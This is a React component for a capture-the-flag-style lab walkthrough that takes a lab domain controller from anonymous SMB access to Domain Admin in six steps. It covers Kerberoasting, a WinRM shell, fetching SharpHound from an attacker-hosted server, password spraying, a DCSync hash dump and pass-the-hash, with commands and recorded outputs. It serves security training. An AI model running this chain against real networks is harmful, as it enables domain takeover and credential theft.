import { Fragment, useState, type ReactNode } from "react";
import { Check, Copy, Loader2, Play, RotateCcw, X } from "lucide-react";
import { Pill } from "../components/ui";
import bhSvc from "../assets/labs/athe_svc_to_domainadmin.png";
import bhT0 from "../assets/labs/athe_to_to_domainadmin.png";

type LabCommand = {
  label: string;
  command: string;
  output: string;
};

type LabStep = {
  n: string;
  title: string;
  goal: string;
  blocks: LabCommand[];
  what: string;
  why: string;
  look: string;
  bloodhound?: boolean;
};

const STEPS: LabStep[] = [
  {
    n: "01",
    title: "Recon",
    goal: "Identify the host, domain, and open services with zero credentials.",
    blocks: [
      {
        label: "bash",
        command: "nmap -sC -sV 10.0.16.216 -oN nmap.txt",
        output: `PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap          {{Domain: DRY.MARTINI.BARS}}
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
3389/tcp open  ms-wbt-server
!!5985/tcp open  wsman
| smb2-security-mode:
|   3.1.1: {{signing enabled but not required}}
|_  RDP certificate: {{CN=DC01.DRY.MARTINI.BARS}}
Service Info: Host: DC01; OS: Windows`,
      },
    ],
    what: "[[nmap]] scans ports and runs NSE scripts. [[-sC]] runs defaults, [[-sV]] fingerprints versions, [[-oN]] saves the report.",
    why: "NSE scripts leak the domain and services. Every later step depends on what is open.",
    look: "[[88/389/445/636/3268]] = DC · [[5985]] = WinRM · signing not required",
  },
  {
    n: "02",
    title: "Anonymous SMB",
    goal: "Get a first credential from a non-standard share with a null session.",
    blocks: [
      {
        label: "bash",
        command: `smbclient -L //10.0.16.216/ -N
smbclient //10.0.16.216/notes -N      # ls ; get notes.txt`,
        output: `Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
!!notes           Disk
SYSVOL          Disk      Logon server share

smb: \\> ls
notes.txt
smb: \\> get notes.txt
getting file \\notes.txt of size 23 as notes.txt

$ cat notes.txt
creds
!!mprice:*martini*`,
      },
    ],
    what: "[[smbclient]] is Samba's SMB client. [[-L]] lists shares, [[-N]] connects with no password (null session), [[get]] pulls a file.",
    why: "Null sessions need no username and trigger no lockout. Custom shares often hold human notes.",
    look: "[[notes]] is non-standard. [[notes.txt]] leaks [[mprice:*martini*]]",
  },
  {
    n: "03",
    title: "Validate & enumerate",
    goal: "Prove the credential works, then list users and the domain SID.",
    blocks: [
      {
        label: "bash",
        command: `nxc smb 10.0.16.216 -u mprice -p '*martini*'
impacket-lookupsid 'mprice:*martini*@10.0.16.216'`,
        output: `!!SMB  10.0.16.216  445  DC01  [+] DRY.MARTINI.BARS\\mprice:*martini*

!!Domain SID is: S-1-5-21-3716536509-2861296316-2740169710
...
1104: DRY\\mprice      (SidTypeUser)
!!1105: DRY\\athena.t0   (SidTypeUser)
!!1106: DRY\\ATHENA_SVC  (SidTypeUser)`,
      },
    ],
    what: "[[nxc smb]] tests an NTLM logon. [[lookupsid]] walks user RIDs over MS-LSARPC and resolves each to a name and SID.",
    why: "SMB validates any domain user. lookupsid resolves names over LSARPC without LDAP rights.",
    look: "valid user · [[athena.t0]] · [[ATHENA_SVC]] service account · domain SID",
  },
  {
    n: "04",
    title: "Kerberoast & crack",
    goal: "Request a TGS for the service account and crack it offline.",
    blocks: [
      {
        label: "bash",
        command: `impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.txt --show`,
        output: `ServicePrincipalName         Name        MemberOf                                           PasswordLastSet              LastLogon
---------------------------  ----------  -------------------------------------------------  ---------------------------  ---------
!!HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,...   2026-01-21 00:20:32.856622   <never>
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$HTTP/athena.dry.martini.bar~$... [saved to tgs.txt]

@@Status...........: Cracked
Recovered........: 1/1 (100.00%)
@@ATHENA_SVC:1dirtymartini`,
      },
    ],
    what: "[[GetUserSPNs]] asks the KDC for a TGS of any account with an SPN; [[-request]] saves it. [[hashcat]] cracks the RC4 ticket offline (mode 13100).",
    why: "Any domain user can request an SPN ticket. It cracks offline with no lockout or failed-login noise.",
    look: "[[ATHENA_SVC]] in **Remote Management Users** · crack gives [[1dirtymartini]]",
  },
  {
    n: "05",
    title: "WinRM shell & BloodHound",
    goal: "Log in over WinRM, then collect the domain graph from inside.",
    blocks: [
      {
        label: "bash",
        command: `nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini'
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'`,
        output: `!!WINRM  10.0.16.216  5985  DC01  [+] DRY.MARTINI.BARS\\athena_svc:1dirtymartini (Pwn3d!)
*Evil-WinRM* PS C:\\Users\\ATHENA_SVC\\Documents> whoami
!!dry\\athena_svc
*Evil-WinRM* PS C:\\Users\\ATHENA_SVC\\Documents> hostname
DC01`,
      },
      {
        label: "attacker host",
        command: "cd /usr/share/sharphound && python3 -m http.server 8000",
        output: "Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...",
      },
      {
        label: "powershell · WinRM session",
        command: `Invoke-WebRequest -Uri http://10.200.147.153:8000/SharpHound.exe -OutFile .\\SharpHound.exe
.\\SharpHound.exe -c All
download 20261220232211_BloodHound.zip`,
        output: `StatusCode        : 200
ContentLength     : 107520

2026-12-20 23:22:11 [*] SharpHound 2.3.0 started
[*] Collection method: All
[*] Collecting: LocalAdmin, Session, Trusts, ACL, Container, RDP, GPOLocalGroup, LoggedOn, ObjectProps, Default
!![*] 313 objects collected in ~12s
!![*] Written: 20261220232211_BloodHound.zip`,
      },
    ],
    what: "WinRM is PowerShell remoting on 5985; [[nxc]] and [[evil-winrm]] authenticate and run commands. SharpHound collects AD sessions, ACLs, and trusts for BloodHound.",
    why: "Roast showed Remote Management Users and 5985 is open. SharpHound runs in-domain and maps sessions and ACLs.",
    look: "[[athena.t0]] is a direct member of **Domain Admins**",
    bloodhound: true,
  },
  {
    n: "06",
    title: "Reuse → DCSync",
    goal: "Spray the reused password, land on Domain Admin, dump NTDS.",
    blocks: [
      {
        label: "bash · gate check + spray",
        command: `nxc ldap 10.0.16.216 --pass-pol                      # ALWAYS first
nxc smb 10.0.16.216 -u users.txt -p '1dirtymartini' --continue-on-success -t 1`,
        output: `Password Policy:
  Minimum password length : 7
!!  Lockout threshold       : 5
  Lockout duration        : 30 minutes

SMB   10.0.16.216  445  DC01  [-] Connection Error: The NETBIOS connection with the remote host timed out.
!!SMB   10.0.16.216  445  DC01  [+] DRY.MARTINI.BARS\\athena.t0:1dirtymartini (Pwn3d!)
!!SMB   10.0.16.216  445  DC01  [+] DRY.MARTINI.BARS\\ATHENA_SVC:1dirtymartini`,
      },
      {
        label: "bash · DCSync",
        command:
          "impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -dc-ip 10.0.16.216 -just-dc-ntlm -outputfile ntds_dump",
        output: `[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
!!Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
!!krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:c044d8823c6f360fba86757c85cc2a99:::
@@[*] Saved to ntds_dump.ntds`,
      },
      {
        label: "bash · use the hash",
        command: `nxc smb 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36
nxc winrm 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36`,
        output: `@@SMB   10.0.16.216  445  DC01  [+] DRY.MARTINI.BARS\\Administrator:d5cad8a9782b2879bf316f56936f1e36
@@WINRM 10.0.16.216  5985  DC01  [+] DRY.MARTINI.BARS\\Administrator:d5cad8a9782b2879bf316f56936f1e36 (Pwn3d!)`,
      },
    ],
    what: "[[--pass-pol]] reads the lockout policy; [[nxc smb]] sprays one password across users. [[secretsdump]] replicates hashes via DRSUAPI (DCSync); [[-H]] authenticates with the NT hash directly.",
    why: "athena.t0 is DA, so it holds replication rights. DCSync dumps every hash; the NT hash is the NTLM credential.",
    look: "[[athena.t0 (Pwn3d!)]] · [[Administrator]] and [[krbtgt]] in [[ntds_dump.ntds]]",
  },
];

function renderInline(text: string): ReactNode {
  const parts = text.split(/(\[\[.*?\]\]|\*\*.*?\*\*|\{\{.*?\}\})/g);
  return parts.map((part, index) => {
    if (part.startsWith("[[")) {
      return (
        <code
          key={index}
          className="mx-0.5 rounded border border-line bg-panel2 px-1 py-0.5 text-[0.9em] text-ink"
        >
          {part.slice(2, -2)}
        </code>
      );
    }
    if (part.startsWith("**")) {
      return (
        <strong key={index} className="font-semibold text-ink">
          {part.slice(2, -2)}
        </strong>
      );
    }
    if (part.startsWith("{{")) {
      return (
        <span key={index} className="lab-hl-v">
          {part.slice(2, -2)}
        </span>
      );
    }
    return part;
  });
}

function renderOutput(text: string): ReactNode {
  const lines = text.split("\n");
  return lines.map((line, index) => {
    let node: ReactNode;
    if (line.startsWith("!!")) {
      node = <span className="lab-hl-key">{renderInline(line.slice(2))}</span>;
    } else if (line.startsWith("@@")) {
      node = <span className="lab-hl-ok">{renderInline(line.slice(2))}</span>;
    } else {
      node = renderInline(line);
    }
    return (
      <Fragment key={index}>
        {node}
        {index < lines.length - 1 ? "\n" : null}
      </Fragment>
    );
  });
}

function LabCommandBlock({ label, command, output }: LabCommand) {
  const [copied, setCopied] = useState(false);
  const [running, setRunning] = useState(false);
  const [shown, setShown] = useState(false);

  const copy = async () => {
    try {
      await navigator.clipboard.writeText(command);
      setCopied(true);
      window.setTimeout(() => setCopied(false), 1300);
    } catch {
      setCopied(false);
    }
  };

  const run = () => {
    if (running) return;
    setRunning(true);
    window.setTimeout(() => {
      setRunning(false);
      setShown(true);
    }, 450);
  };

  return (
    <div className="term">
      <div className="term-bar">
        <span className="truncate">{label}</span>
        <span className="flex flex-none items-center gap-1.5">
          <button type="button" onClick={run} className="lab-term-btn lab-run-btn" disabled={running}>
            {running ? (
              <Loader2 size={11} className="animate-spin" />
            ) : shown ? (
              <RotateCcw size={10} />
            ) : (
              <Play size={10} />
            )}
            {running ? "Running" : shown ? "Re-run" : "Run"}
          </button>
          <button type="button" onClick={copy} className="lab-term-btn" aria-label="Copy command">
            {copied ? <Check size={11} /> : <Copy size={11} />}
            {copied ? "copied" : "copy"}
          </button>
        </span>
      </div>
      <pre>{command}</pre>
      {shown ? (
        <div className="lab-out">
          <div className="lab-out-head">
            <span>Recorded output</span>
            <span>static lab capture</span>
          </div>
          <pre>{renderOutput(output)}</pre>
        </div>
      ) : null}
    </div>
  );
}

export default function MartiniADLab() {
  const [zoom, setZoom] = useState<{ src: string; alt: string } | null>(null);

  return (
    <div className="space-y-7">
      <div>
        <div className="mb-2 flex flex-wrap items-center gap-2">
          <Pill tone="warn">intermediate</Pill>
          <Pill tone="neutral">45 min</Pill>
          <Pill tone="red">Lab 01</Pill>
        </div>
        <h2 className="hero-title">MartiniAD · Black-Box AD Chain</h2>
        <p className="max-w-[72ch] text-sm text-muted">
          One Domain Controller, no credentials. Anonymous SMB to Domain Admin in six steps.
        </p>
      </div>

      <div className="grid overflow-hidden rounded-xl border border-line bg-panel md:grid-cols-[1.1fr_1fr_1.35fr]">
        <div className="border-b border-line p-4 md:border-b-0 md:border-r">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-red">Scope</div>
          <div className="grid gap-0.5">
            <span className="mono text-[16px] font-semibold text-ink">10.0.16.216</span>
            <span className="mono break-words text-[12px] text-muted">DC01.DRY.MARTINI.BARS</span>
          </div>
        </div>
        <div className="border-b border-line p-4 md:border-b-0 md:border-r">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-amber">Goal</div>
          <div className="text-[14.5px] font-semibold leading-snug text-ink">
            Domain Admin <span className="text-red">+</span> NTDS hashes
          </div>
        </div>
        <div className="p-4">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-blue">Rules</div>
          <ul className="grid gap-1 text-[12.5px] text-muted">
            {["Stay in scope", "Offline cracking", "Check password policy before spraying"].map(
              (rule) => (
                <li key={rule} className="flex items-start gap-2">
                  <span className="mt-[7px] h-[5px] w-[5px] flex-none rounded-full bg-line" />
                  {rule}
                </li>
              ),
            )}
          </ul>
        </div>
      </div>

      {STEPS.map((step) => (
        <section key={step.n} className="border-t border-line pt-5">
          <div className="flex items-start gap-3">
            <span className="mono pt-0.5 text-[22px] font-semibold leading-none text-red">
              {step.n}
            </span>
            <div>
              <h3 className="text-[19px] font-bold leading-tight text-ink">{step.title}</h3>
              <p className="mt-1 max-w-[64ch] text-[13.5px] text-muted">{step.goal}</p>
            </div>
          </div>

          <div className="mt-3 space-y-2.5">
            {step.blocks.map((block) => (
              <LabCommandBlock key={block.label} {...block} />
            ))}
          </div>

          {step.bloodhound ? (
            <div className="mt-4">
              <div className="mb-2 text-[11px] font-semibold uppercase tracking-[0.08em] text-muted">
                BloodHound paths
              </div>
              <div className="grid gap-2.5">
                <figure className="overflow-hidden rounded-lg border border-line bg-panel">
                  <img
                    src={bhSvc}
                    alt="BloodHound graph: ATHENA_SVC CanPSRemote to DC01, DCSync to DRY.MARTINI.BARS, Contains to Domain Admins"
                    className="block h-auto w-full cursor-zoom-in bg-[#060a12]"
                    onClick={() => setZoom({ src: bhSvc, alt: "BloodHound Graph A" })}
                  />
                  <figcaption className="border-t border-line px-3 py-2 text-[12.5px] leading-relaxed text-muted">
                    {renderInline(
                      "**Graph A** · [[ATHENA_SVC]] [[CanPSRemote]] → [[DC01]]. [[DCSync]] belongs to the DC, not the user; [[Contains]] is directory structure. Practical read: a shell on the DC, one hop from DA.",
                    )}
                  </figcaption>
                </figure>
                <figure className="overflow-hidden rounded-lg border border-line bg-panel">
                  <img
                    src={bhT0}
                    alt="BloodHound graph: ATHENA.T0 is a direct MemberOf Domain Admins"
                    className="block h-auto w-full cursor-zoom-in bg-[#060a12]"
                    onClick={() => setZoom({ src: bhT0, alt: "BloodHound Graph B" })}
                  />
                  <figcaption className="border-t border-line px-3 py-2 text-[12.5px] leading-relaxed text-muted">
                    {renderInline(
                      "**Graph B** · [[athena.t0]] is a direct member of **Domain Admins** · the pivot for the reuse spray. Click any graph to enlarge.",
                    )}
                  </figcaption>
                </figure>
              </div>
            </div>
          ) : null}

          <div className="mt-4 grid gap-1.5 text-[13px] leading-relaxed">
            {(
              [
                ["What", step.what],
                ["Why", step.why],
                ["Look for", step.look],
              ] as const
            ).map(([label, value]) => (
              <div key={label} className="grid gap-0.5 sm:grid-cols-[68px_minmax(0,1fr)] sm:gap-3">
                <span className="pt-0.5 text-[11px] uppercase tracking-[0.08em] text-muted">
                  {label}
                </span>
                <span className="text-muted">{renderInline(value)}</span>
              </div>
            ))}
          </div>
        </section>
      ))}

      <footer className="flex flex-wrap items-center justify-between gap-3 border-t border-line pt-4 text-[12px] text-muted">
        <span>Recorded outputs are static captures; Run replays them on this page.</span>
        <span>
          Credit:{" "}
          <a
            href="https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b"
            target="_blank"
            rel="noopener"
            className="text-red no-underline hover:underline"
          >
            Hack Smarter · MartiniAD course
          </a>
        </span>
      </footer>

      {zoom ? (
        <div
          className="fixed inset-0 z-[100] flex items-center justify-center bg-black/80 p-4 backdrop-blur-sm"
          onClick={() => setZoom(null)}
        >
          <div
            className="flex max-h-[92vh] w-full max-w-[94vw] flex-col overflow-hidden rounded-xl border border-line bg-[#060a12] shadow-[0_20px_60px_rgba(0,0,0,0.6)]"
            onClick={(event) => event.stopPropagation()}
          >
            <div className="flex items-center justify-between gap-4 border-b border-[#1c2740] px-3 py-2 text-[11px] uppercase tracking-[0.07em] text-[#7488a6]">
              <span>{zoom.alt}</span>
              <button
                type="button"
                onClick={() => setZoom(null)}
                className="lab-term-btn"
                aria-label="Close enlarged graph"
              >
                <X size={11} />
                Close
              </button>
            </div>
            <img src={zoom.src} alt={zoom.alt} className="block min-h-0 flex-1 object-contain" />
          </div>
        </div>
      ) : null}
    </div>
  );
}
